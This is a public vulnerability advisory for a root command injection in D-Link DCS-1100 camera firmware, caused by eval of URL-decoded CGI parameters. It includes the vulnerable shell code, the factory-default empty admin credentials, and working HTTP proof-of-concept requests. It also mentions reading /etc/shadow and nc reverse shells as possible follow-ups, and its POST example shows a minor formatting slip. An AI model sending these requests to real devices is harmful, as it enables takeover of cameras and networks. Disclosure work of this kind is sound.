# [CVE-2026-156591] D-Link DCS-1100 1.08.8707 OS Command Injection

## VulDB Submission Fields

- Vendor: D-Link
- Product: DCS-1100
- Version or Commit: 1.08.8707 (Rev.A, image `DCS-1100L_DCS-1130L_1.08_8707.bin`, SHA-256 `b472a423b7aa20855fa0b5ebd2508e337fb933c67e43630f3aba196bf5fe1c57`)
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/d-link-dcs-1100/01-shell-cgi-eval-command-injection
- Description:

```
An OS command injection vulnerability was discovered in D-Link DCS-1100 firmware v1.08.8707. The shell CGI framework used by the web interface evaluates the decoded query string without quoting: /var/www/infMain.sh and /var/www/cgiMain.sh execute `eval $(urlDecode "$QUERY_STRING")` for GET requests, `read PARAMETERS; eval $(urlDecode "$PARAMETERS")` for application/x-www-form-urlencoded POST bodies and `eval $(formData ...)` for multipart bodies. urlDecode only escapes double quotes and backslashes when it emits `name="value"` lines, so shell command substitutions such as `$(command)` or backticks in a parameter value survive into the string that eval parses a second time and are executed by the CGI shell, which runs as root. Every /config/*.cgi wrapper (httpport.cgi, firmwareupgrade.cgi, ddnsproviders.cgi, led.cgi, upnp.cgi, system_reboot.cgi, system_reset.cgi, notify_stream.cgi) and /cgi/logout.cgi and /users/verify.cgi reach this code. The device ships with the administrator account "admin" and an empty password, so a factory-default camera can be attacked with `Authorization: Basic YWRtaW46` only. Reproduction: GET /cgi/logout.cgi?x=%24(touch%20/tmp/pwned) with those credentials executes `touch /tmp/pwned` as root; the HTTP response is 500 while markers such as /tmp/pwned appear on the device. The same request against /config/httpport.cgi gives the same result. Proposed CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The DCS-1100 web UI is implemented partly as shell CGI scripts. The shared framework
(`/var/www/infMain.sh` and `/var/www/cgiMain.sh`) takes the raw query string (or the URL-encoded
POST body), decodes it with `/bin/urlDecode`, and passes the result to `eval`. Because the
decoder protects only `"` and `\` and the result is evaluated a second time, any `$(...)` or
backtick expression embedded in a parameter value is executed as a shell command with root
privileges.

### Affected Product and Firmware

- Vendor: D-Link
- Product: DCS-1100 Rev.A (sold as DCS-1100L); the same image also targets DCS-1130L
- Firmware: **1.08.8707**
  - package SHA-256 `cacbd78ffdbd2d8cd87f1b9e25cd9fd5716800d5ee45d3e3a9a048ad839230e7`
  - image SHA-256 `b472a423b7aa20855fa0b5ebd2508e337fb933c67e43630f3aba196bf5fe1c57`
- Affected files: `/var/www/infMain.sh`, `/var/www/cgiMain.sh`, `/var/www/xmlFunctions.sh`
  (framework), used by all `/config/*.cgi` wrappers, `/cgi/logout.cgi` and `/users/verify.cgi`
- Status: latest published firmware for the DCS-1100 Rev.A (end-of-life product)

### Vulnerability Details and Root Cause

`/var/www/infMain.sh` (identical logic in `/var/www/cgiMain.sh`):

```sh
doIt() {
	onGetSetting
	__dirty="false"
	if [ "$REQUEST_METHOD" = "POST" ]; then
		if [ "$CONTENT_TYPE" = "application/x-www-form-urlencoded" ]; then
			read PARAMETERS
			if [ "$PARAMETERS" != "" ]; then
				eval $(urlDecode "$PARAMETERS") || exit 1
				__dirty="true"
			fi
		else
			eval $(formData "$CONTENT_TYPE") || exit 1
			__dirty="true"
		fi
	elif [ "$REQUEST_METHOD" = "GET" ]; then
		if [ "$QUERY_STRING" != "" ]; then
			eval $(urlDecode "$QUERY_STRING") || exit 1
			__dirty="true"
		fi
	fi
	...
}
```

`urlDecode` emits one `name="value"` line per `&`-separated field (format string `%s="%s"` at
0x00008c10). Inside `sub_8924` (0x00008924) it prefixes `"` and `\` with a backslash, but it
does not escape `$`, backticks, `;`, newlines or any other shell metacharacter. The command
substitution is therefore re-parsed by `eval`:

```
input  : x=$(touch /tmp/pwned)
urlDecode output : x="$(touch /tmp/pwned)"
eval             : runs  touch /tmp/pwned
```

`eval` is normally a shell builtin of `busybox ash`, and the CGI runs as root because lighttpd
is started as root and does not change its uid (`/etc/lighttpd/lighttpd.conf` has no
`server.username`).

Note that the same framework is also used with multipart bodies: `formData` prints
`UPLOAD="..."` built from the attacker-supplied multipart filename, which is subject to the
same evaluation.

### Vulnerable Component / Function / Call Chain

```
HTTP request -> lighttpd (sbin/lighttpd, root)
             -> /var/www/cgi/logout.cgi            (shell)
                   . ../xmlFunctions.sh
                   . ../cgiMain.sh  ->  doIt()
                        eval $(urlDecode "$QUERY_STRING")
                              -> /bin/urlDecode  prints name="value" (only " and \ escaped)
                        eval parses the string again -> command substitution -> root shell
```

`/var/www/infMain.sh` is sourced by every `/config/*.cgi` shell wrapper; `/var/www/cgiMain.sh`
is sourced by `/cgi/logout.cgi`.

### Authentication Requirements and Attack Conditions

- `/config/*` uses HTTP Basic authentication with `require => user=admin`.
- `/cgi/logout.cgi` and `/users/verify.cgi` require a valid user when `LiveAuth_byte == 1`
  (factory default).
- The factory database (`/etc/db/dbinput.db`) contains `_AdminUser = "admin"` and
  `AdminPasswd = ""`; the htdigest file generated at boot therefore accepts `admin:` — the
  default credentials of the camera. No user interaction is needed.

### Proof of Concept and Reproduction

```
GET /cgi/logout.cgi?x=%24(touch%20/tmp/pwned) HTTP/1.1
Host: <camera>
Authorization: Basic YWRtaW46
Connection: close
```

Expected result: HTTP 500 (the script aborts after the injected command) and the file
`/tmp/pwned` is created on the device with root ownership. The equivalent POST form is:

```
POST /config/httpport.cgi HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 26

x=$(touch /tmp/pwned)HTTP
```

A command whose output is not needed can be used to avoid any side effect other than the
intended proof (`touch`); arbitrary commands such as `reboot`, `cat /etc/shadow` or
`nc`-based reverse shells execute with the same privileges.

### Observed Results and Evidence

Verified against the extracted root filesystem running under QEMU ARM with the firmware's own
`/sbin/lighttpd` and its original `/etc/lighttpd/lighttpd.conf`:

1. A normal `GET /cgi/logout.cgi` with `admin:` returns HTTP 200 and the logout XML document.
2. `GET /cgi/logout.cgi?x=%24(touch%20/tmp/pwned)` returns HTTP 500, and
   `/tmp/pwned` appears in the CGI's filesystem — the injected command ran as root
   (`uid=0`).
3. The same result is obtained through `/config/httpport.cgi`, i.e. the whole `/config/`
   NIPCA wrapper set is affected.

### Security Impact

Remote arbitrary command execution with root privileges on the camera. An attacker can read
and modify the device configuration, disable monitoring, pivot into the LAN, or install
persistent access. On factory-default devices the administrator password is empty, so no
credentials have to be guessed.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
- CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H (8.8)

### Related CVEs / Novelty Analysis

CVE-2013-1599 describes command injection in `/var/www/cgi-bin/rtpd.cgi`, a different CGI of
older firmware; the DCS-1100 CVEs from 2017 cover rtspd, dldps2121, mp4ts, orthrus and the
telnet daemon. None of them describes the shell CGI framework of 1.08.8707, the
`eval $(urlDecode ...)` construct, or this endpoint set. Searches for `infMain.sh`,
`cgiMain.sh`, `urlDecode` and the firmware version returned no matching public report. This is
assessed as a new, independent vulnerability, separate from the stack overflow in
`/bin/urlDecode` (different file, different CWE, different fix).

### Suggested Remediation

- Do not use `eval` on decoded request data; parse `name=value` pairs and assign them
  explicitly (or use a whitelist of accepted parameter names).
- If `eval` must be kept, single-quote values and escape `'`, `$`, backticks and newlines.
- Replace the shell CGI framework with bounded native code.
- Force a password change at first login; never ship an empty administrator password.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process. The vulnerability is
tracked as CVE-2026-156591 (VDB-462553). This directory is the public advisory.
